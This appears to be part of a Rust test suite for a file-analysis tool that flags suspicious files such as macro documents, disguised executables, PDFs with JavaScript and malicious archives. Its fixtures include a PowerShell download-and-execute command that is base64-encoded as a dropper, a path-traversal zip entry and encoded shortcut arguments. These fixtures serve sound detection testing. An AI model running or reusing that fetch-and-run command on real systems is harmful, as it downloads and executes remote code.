        assert!(matches!(err, AnalyzeError::NotAFile));
    }

    #[test]
    fn oversized_file_is_skipped_without_hashes() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("big.exe");
        fs::write(&path, minimal_pe()).unwrap();
        let limits = AnalysisLimits {
            max_file_bytes: 16,
            ..Default::default()
        };
        let report = analyze_path(&path, &limits).unwrap();
        assert_eq!(report.status, "too_large");
        assert!(report.hashes.is_none());
        assert!(report.entropy.is_none());
        assert!(report.signature.is_none());
        assert_eq!(report.real_type, "pe");
        assert_eq!(report.size_bytes, 0x400);
        assert_eq!(report.support_level, support::IDENTITY);
        assert!(ids(&report).contains(&"file.too_large"));
        // The PE header is hidden under an .exe name, so no mismatch here.
        assert!(
            !ids(&report).contains(&"file.extension_mismatch"),
            "{:?}",
            report.findings
        );
    }

    #[test]
    fn script_with_encoded_command_is_routed_to_script_analyzer() {
        let payload = "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')";
        let encoded = base64::engine::general_purpose::STANDARD.encode(
            payload
                .encode_utf16()
                .flat_map(|u| u.to_le_bytes())
                .collect::<Vec<u8>>(),
        );
        let script = format!("powershell.exe -NoProfile -EncodedCommand {encoded}\r\n");
        let limits = AnalysisLimits::default();
        let report = analyze_bytes("dropper.ps1", script.as_bytes(), &limits);
        assert_eq!(report.real_type, "text");
        assert_eq!(report.support_level, support::HEURISTICS);
        assert_eq!(report.details["route"], "script");
        assert_eq!(report.details["script"]["encoding"], "utf-8");
        assert!(report.details["script"]["lineCount"].as_u64().unwrap() >= 1);
        let rule_ids = ids(&report);
        assert!(
            rule_ids.contains(&"script.powershell_encoded_command"),
            "{rule_ids:?}"
        );
        assert!(
            rule_ids.contains(&"script.encoded_command_payload"),
            "{rule_ids:?}"
        );
        assert!(
            !rule_ids.contains(&"file.extension_mismatch"),
            "{rule_ids:?}"
        );
    }

    #[test]
    fn plain_text_file_is_identity_only() {
        let limits = AnalysisLimits::default();
        let report = analyze_bytes(
            "notes.txt",
            "merhaba dünya\nikinci satır\n".as_bytes(),
            &limits,
        );
        assert_eq!(report.real_type, "text");
        assert_eq!(report.support_level, support::IDENTITY);
        assert_eq!(report.details["route"], "text");
        assert_eq!(report.details["text"]["lineCount"], 2);
        assert!(report.findings.is_empty(), "{:?}", report.findings);
    }

    #[test]
    fn empty_file_is_unknown_support() {
        let limits = AnalysisLimits::default();
        let report = analyze_bytes("empty.txt", b"", &limits);
        assert_eq!(report.real_type, "empty");
        assert_eq!(report.support_level, support::UNKNOWN);
        assert_eq!(report.details["route"], "empty");
        assert!(report.findings.is_empty(), "{:?}", report.findings);
    }

    #[test]
    fn docx_with_macro_is_routed_to_ooxml_analyzer() {
        let limits = AnalysisLimits::default();
        let report = analyze_bytes("report.docm", &docx_with_macro(), &limits);
        assert_eq!(report.real_type, "zip");
        assert_eq!(report.support_level, support::HEURISTICS);
        assert_eq!(report.details["route"], "ooxml");
        assert_eq!(report.details["ooxml"]["hasMacros"], true);
        assert_eq!(report.details["ooxml"]["kind"], "word");
        let rule_ids = ids(&report);
        assert!(rule_ids.contains(&"doc.ooxml_macro"), "{rule_ids:?}");
        assert!(
            !rule_ids.contains(&"file.extension_mismatch"),
            "{rule_ids:?}"
        );
    }

    #[test]
    fn generic_zip_named_as_docx_is_not_treated_as_ooxml() {
        let limits = AnalysisLimits::default();
        let zip = build_zip(&[("payload.exe", b"MZ")]);
        let report = analyze_bytes("fake.docx", &zip, &limits);
        assert_eq!(report.real_type, "zip");
        assert_eq!(report.details["route"], "archive");
        assert!(
            ids(&report).contains(&"archive.executable_inside"),
            "{:?}",
            report.findings
        );
    }

    #[test]
    fn msix_manifest_is_routed_to_msix_analyzer() {
        let manifest = br#"<?xml version="1.0" encoding="utf-8"?>
<Package xmlns="http://schemas.microsoft.com/appx/manifest/foundation/windows10">
  <Identity Name="Demo.App" Publisher="CN=Demo" Version="1.0.0.0" />
  <Properties><DisplayName>Demo</DisplayName></Properties>
  <Capabilities>
    <rescap:Capability xmlns:rescap="http://schemas.microsoft.com/appx/manifest/foundation/windows10/restrictedcapabilities" Name="runFullTrust" />
  </Capabilities>
</Package>"#;
        let package = build_zip(&[("AppxManifest.xml", manifest), ("Demo.exe", b"MZ")]);
        let limits = AnalysisLimits::default();
        let report = analyze_bytes("demo.msix", &package, &limits);
        assert_eq!(report.details["route"], "msix");
        assert_eq!(report.details["msix"]["name"], "Demo.App");
        assert_eq!(report.details["msix"]["hasFullTrust"], true);
        assert!(
            ids(&report).contains(&"doc.msix_full_trust"),
            "{:?}",
            report.findings
        );
    }

    #[test]
    fn plain_zip_is_routed_to_archive_analyzer() {
        let zip = build_zip(&[
            ("../../evil.bat", b"echo pwn"),
            ("invoice.pdf.exe", b"MZ"),
            ("bin/tool.exe", b"MZ"),
        ]);
        let limits = AnalysisLimits::default();
        let report = analyze_bytes("bundle.zip", &zip, &limits);
        assert_eq!(report.real_type, "zip");
        assert_eq!(report.details["route"], "archive");
        assert_eq!(report.details["archive"]["entryCount"], 3);
        let rule_ids = ids(&report);
        assert!(rule_ids.contains(&"archive.path_traversal"), "{rule_ids:?}");
        assert!(
            rule_ids.contains(&"archive.double_extension"),
            "{rule_ids:?}"
        );
        assert!(
            rule_ids.contains(&"archive.executable_inside"),
            "{rule_ids:?}"
        );
    }

    #[test]
    fn renamed_docx_to_txt_is_flagged_as_medium_mismatch() {
        let limits = AnalysisLimits::default();
        let report = analyze_bytes("notes.txt", &docx_with_macro(), &limits);
        assert_eq!(report.real_type, "zip");
        let mismatch = report
            .findings
            .iter()
            .find(|f| f.rule_id == "file.extension_mismatch")
            .expect("mismatch finding");
        assert_eq!(mismatch.severity, Severity::Medium);
        // The real container is still analysed.
        assert_eq!(report.details["route"], "ooxml");
        assert!(ids(&report).contains(&"doc.ooxml_macro"));
    }

    #[test]
    fn pdf_with_javascript_is_routed_to_pdf_analyzer() {
        let pdf = b"%PDF-1.7\n1 0 obj\n<< /Type /Catalog /OpenAction 5 0 R >>\nendobj\n5 0 obj\n<< /S /JavaScript /JS (app.alert('x')) >>\nendobj\n%%EOF";
        let limits = AnalysisLimits::default();
        let report = analyze_bytes("doc.pdf", pdf, &limits);
        assert_eq!(report.real_type, "pdf");
        assert_eq!(report.details["route"], "pdf");
        assert_eq!(report.details["pdf"]["hasJavascript"], true);
        let rule_ids = ids(&report);
        assert!(rule_ids.contains(&"doc.pdf_javascript"), "{rule_ids:?}");
        assert!(rule_ids.contains(&"doc.pdf_open_action"), "{rule_ids:?}");
    }

    #[test]
    fn rtf_link_and_url_shortcut_are_routed() {
        let limits = AnalysisLimits::default();

        let rtf = b"{\\rtf1 {\\object\\objupdate{\\*\\objdata 0105000002000000}} }";
        let report = analyze_bytes("doc.rtf", rtf, &limits);
        assert_eq!(report.real_type, "rtf");
        assert_eq!(report.details["route"], "rtf");
        assert!(
            ids(&report).contains(&"doc.rtf_objupdate"),
            "{:?}",
            report.findings
        );

        let lnk = build_lnk_unicode("powershell -NoP -enc AAAA");
        let report = analyze_bytes("shortcut.lnk", &lnk, &limits);
        assert_eq!(report.real_type, "lnk");
        assert_eq!(report.details["route"], "lnk");
        let rule_ids = ids(&report);
        assert!(
            rule_ids.contains(&"doc.lnk.suspicious_arguments"),
            "{rule_ids:?}"
        );

        let url = b"[InternetShortcut]\r\nURL=javascript:alert(1)\r\n";
        let report = analyze_bytes("click.url", url, &limits);
        assert_eq!(report.real_type, "url");
        assert_eq!(report.details["route"], "url_shortcut");
        assert!(
            ids(&report).contains(&"doc.url_shortcut.suspicious_scheme"),
            "{:?}",
            report.findings
        );
    }

    #[test]
    fn ole_document_is_routed_to_ole_analyzer() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("legacy.doc");
        {
            let mut comp = cfb::create(&path).unwrap();
            {
                let mut s = comp.create_stream("/WordDocument").unwrap();
                s.write_all(b"word").unwrap();
            }
            comp.create_storage("/VBA").unwrap();
            {
                let mut s = comp.create_stream("/VBA/dir").unwrap();
                s.write_all(b"macro").unwrap();
            }
            comp.flush().unwrap();
        }
        let bytes = fs::read(&path).unwrap();
        let limits = AnalysisLimits::default();
        let report = analyze_bytes("legacy.doc", &bytes, &limits);
        assert_eq!(report.real_type, "ole");
        assert_eq!(report.details["route"], "ole");
        assert_eq!(report.details["ole"]["documentType"], "word");
        assert_eq!(report.details["ole"]["hasMacros"], true);
        assert!(
            ids(&report).contains(&"doc.ole_macro"),
            "{:?}",
            report.findings
        );
        assert!(!ids(&report).contains(&"file.extension_mismatch"));
    }

    #[test]
    fn msi_container_is_detected_as_msi_route_identity_level() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("setup.msi");
        {
            let mut comp = cfb::create(&path).unwrap();
            for name in ["/_StringData", "/_StringPool", "/_Tables"] {
                let mut s = comp.create_stream(name).unwrap();
                s.write_all(b"x").unwrap();
            }
            comp.flush().unwrap();
        }
        let bytes = fs::read(&path).unwrap();
        let limits = AnalysisLimits::default();
        let report = analyze_bytes("setup.msi", &bytes, &limits);
        assert_eq!(report.real_type, "ole");
        assert_eq!(report.details["route"], "msi");
        assert_eq!(report.support_level, support::IDENTITY);
        assert_eq!(report.details["ole"]["documentType"], "msi");
        assert!(
            !ids(&report).contains(&"file.extension_mismatch"),
            "{:?}",
            report.findings
        );
    }

    #[test]
    fn gzip_archive_is_routed_to_archive_analyzer() {
        let mut encoder = flate2::GzBuilder::new()
            .filename("notes.txt")
            .write(Vec::new(), flate2::Compression::default());
        encoder.write_all(&minimal_pe()).unwrap();
        let gz = encoder.finish().unwrap();
        let limits = AnalysisLimits::default();
        let report = analyze_bytes("notes.txt.gz", &gz, &limits);
        assert_eq!(report.real_type, "gzip");
        assert_eq!(report.details["route"], "archive");
        assert_eq!(report.details["archive"]["format"], "gzip");
        assert_eq!(report.details["archive"]["gzipOriginalName"], "notes.txt");
        assert!(
            ids(&report).contains(&"archive.executable_inside"),
            "{:?}",
            report.findings
        );
        assert!(!ids(&report).contains(&"file.extension_mismatch"));
    }

    #[test]
    fn unsupported_archives_report_limitation_with_identity_support() {
        let limits = AnalysisLimits::default();
        let rar = b"Rar!\x1A\x07\x00rest-of-header";
        let report = analyze_bytes("archive.rar", rar, &limits);
        assert_eq!(report.real_type, "rar");
        assert_eq!(report.details["route"], "archive_unsupported");
        assert_eq!(report.support_level, support::IDENTITY);
        assert_eq!(report.details["archive"]["format"], "rar");
        let rule_ids = ids(&report);
        assert!(
            rule_ids.contains(&"archive.unsupported_format"),
            "{rule_ids:?}"
        );
        assert!(
            !rule_ids.contains(&"file.extension_mismatch"),
            "{rule_ids:?}"
        );

        let bz = b"BZh91AY&SY";
        let report = analyze_bytes("archive.bz2", bz, &limits);
        assert_eq!(report.real_type, "bzip2");
        assert_eq!(report.details["archive"]["format"], "bzip2");
        assert!(
            ids(&report).contains(&"archive.unsupported_format"),
            "{:?}",
            report.findings
        );
    }

    #[test]
    fn corrupt_known_format_produces_parse_error_finding() {
        let limits = AnalysisLimits::default();
        // ZIP magic passes detection, but the archive structure is garbage.
        let mut broken = b"PK\x03\x04".to_vec();
        broken.extend_from_slice(&[0xFF; 200]);
        let report = analyze_bytes("broken.zip", &broken, &limits);
        assert_eq!(report.real_type, "zip");
        assert_eq!(report.support_level, support::IDENTITY);
        assert_eq!(report.details["route"], "archive");
        assert!(
            ids(&report).contains(&"file.parse_error"),
            "{:?}",
            report.findings
        );
        assert!(
            !ids(&report).contains(&"file.extension_mismatch"),
            "{:?}",
            report.findings
        );
    }

    #[test]
    fn high_entropy_blob_gets_entropy_finding() {
        // Deterministic xorshift32 bytes are close to uniform (entropy ~8).
        let mut state = 0x1234_5678u32;
        let mut data = Vec::with_capacity(70_000);
        for _ in 0..70_000 {
            state ^= state << 13;
            state ^= state >> 17;
            state ^= state << 5;
            data.push((state >> 24) as u8);
        }
        let limits = AnalysisLimits::default();
        let report = analyze_bytes("blob.dat", &data, &limits);
        assert!(report.entropy.unwrap() > 7.5);
        assert!(
            ids(&report).contains(&"file.high_entropy"),
            "{:?}",
            report.findings
        );
    }

    #[test]
    fn zero_time_budget_reports_budget_exhausted() {
        let limits = AnalysisLimits {
            max_analysis_secs: 0,
            ..Default::default()
        };
        let report = analyze_bytes("notes.txt", b"hello world\n", &limits);
        assert_eq!(report.details["route"], "budget_exhausted");
        assert!(
            ids(&report).contains(&"file.time_budget"),
            "{:?}",
            report.findings
        );
        // Hashes are computed before routing, so identity data is still present.
        assert!(report.hashes.is_some());
    }

    #[test]
    fn findings_are_sorted_by_severity_and_normalised() {
        let limits = AnalysisLimits::default();
        let report = analyze_bytes("invoice.pdf", &minimal_pe(), &limits);
        let ranks: Vec<u8> = report.findings.iter().map(|f| f.severity.rank()).collect();
        let mut sorted = ranks.clone();
        sorted.sort_unstable_by(|a, b| b.cmp(a));
        assert_eq!(ranks, sorted, "findings should be ordered by severity desc");
    }
}
